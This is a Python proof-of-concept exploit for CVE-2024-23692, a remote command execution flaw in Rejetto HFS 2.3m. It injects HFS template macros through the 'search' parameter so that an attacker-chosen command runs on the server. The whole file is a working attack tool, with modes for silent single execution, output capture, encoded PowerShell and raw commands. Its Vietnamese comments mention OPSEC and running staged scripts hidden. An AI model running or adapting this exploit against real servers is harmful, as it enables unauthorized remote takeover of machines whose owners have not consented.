#!/usr/bin/env python3
# -*- coding: utf-8 -*-
r"""CVE-2024-23692 — Rejetto HFS 2.3m — PoC (theo verylazytech/CVE-2024-23692.sh).

Cơ chế: tham số 'search' được echo vào template trước khi HFS xử lý macro.
  %25xxx%25url%25:%password%}   -> kích hoạt symbol %url% + thoát escape
  {.exec|{.?cmd.}|...}           chạy chuỗi trong tham số 'cmd'
  {.break.}                      chặn HFS xử lý template lần nữa (nếu không: exec chạy nhiều lần (đo được 7))

Chế độ:
  (mặc định)     1 lần/request, KHÔNG in output:
                 {.exec|{.?cmd.}|timeout=15|out=abc.}{.break.}  (nhánh captureExec)
  --show         giữ kiểu verylazytech (out=abc + RESULT + {.^abc.}) -> CÓ output
                 nhưng HFS sẽ xử lý template nhiều lần -> lệnh bị chạy lặp. Chỉ dùng cho lệnh vô hại (whoami).
  --ps           dùng powershell -enc (bản gốc verylazytech) — OPSEC kém, tránh.
  --raw          KHÔNG bọc "cmd /c": gửi nguyên chuỗi làm lệnh (vd 'wscript "C:\...\stage.vbs"' để chạy hidden).

Cách dùng:
  python3 hfs_cve2024_23692.py <url> "<command>" [--show] [--ps]
"""
import base64
import re
import socket
import sys
import urllib.parse


def build_path(command: str, mode: str = "plain", show: bool = False, raw: bool = False) -> str:
    if mode == "ps":
        ps = "echo [S]; " + command + "; echo [S];"
        b64 = base64.b64encode(ps.encode("utf-16le")).decode()
        cmd_value = "cmd /c powershell -enc " + b64
    else:
        cmd_value = command if raw else "cmd /c " + command
    cmd_param = urllib.parse.quote_plus(cmd_value)
    if show:
        search = ("%25xxx%25url%25:%password%}{.exec|{.?cmd.}|timeout=15|out=abc.}"
                  "{.?n.}{.?n.}RESULT:{.?n.}{.^abc.}===={.?n.}")
    else:
        # captureExec (|timeout|out) + .break.: chay 1 lan, khong in output.
        # KHONG dung {.exec|{.?cmd.}.} tran: HFS exec() thay dau cham (vd "stage.bat",
        # "http://...") -> tuong ca chuoi la file -> ShellExecute fail.
        search = "%25xxx%25url%25:%password%}{.exec|{.?cmd.}|timeout=15|out=abc.}{.break.}"
    return "/?n=%0A&cmd=" + cmd_param + "&search=" + search


def exploit(host: str, port: int, command: str, mode: str = "plain", show: bool = False,
            timeout: float = 60.0, raw: bool = False) -> str:
    path = build_path(command, mode, show, raw)
    req = ("GET " + path + " HTTP/1.1\r\nHost: " + host + "\r\nConnection: close\r\n\r\n").encode()
    with socket.create_connection((host, port), timeout=timeout) as s:
        s.sendall(req)
        data = b""
        while True:
            try:
                chunk = s.recv(65536)
            except socket.timeout:
                break
            if not chunk:
                break
            data += chunk
    body = data.split(b"\r\n\r\n", 1)[1] if b"\r\n\r\n" in data else data
    return body.decode("utf-8", "replace")


def main() -> int:
    args = [a for a in sys.argv[1:] if not a.startswith("--")]
    mode = "ps" if "--ps" in sys.argv else "plain"
    show = "--show" in sys.argv
    raw = "--raw" in sys.argv
    if len(args) < 2:
        print(__doc__)
        return 1
    url, command = args[0], args[1]
    if url.startswith("http://"):
        url = url[len("http://"):]
    host, _, rest = url.partition("/")
    port = 80
    if ":" in host:
        host, _, p = host.partition(":")
        port = int(p)
    out = exploit(host, port, command, mode, show, raw=raw)
    if show:
        parts = out.split("[S]")
        if len(parts) >= 3:
            print(parts[1].strip())
            return 0
        m = re.search(r"RESULT:\s*(.*?)\s*====", out, re.S)
        if m:
            print(m.group(1).strip())
            return 0
        print("[-] no output marker; response head:")
        print(out[:600])
    else:
        print("[+] sent (single exec, no output, %d bytes response)" % len(out))
    return 0


if __name__ == "__main__":
    sys.exit(main())
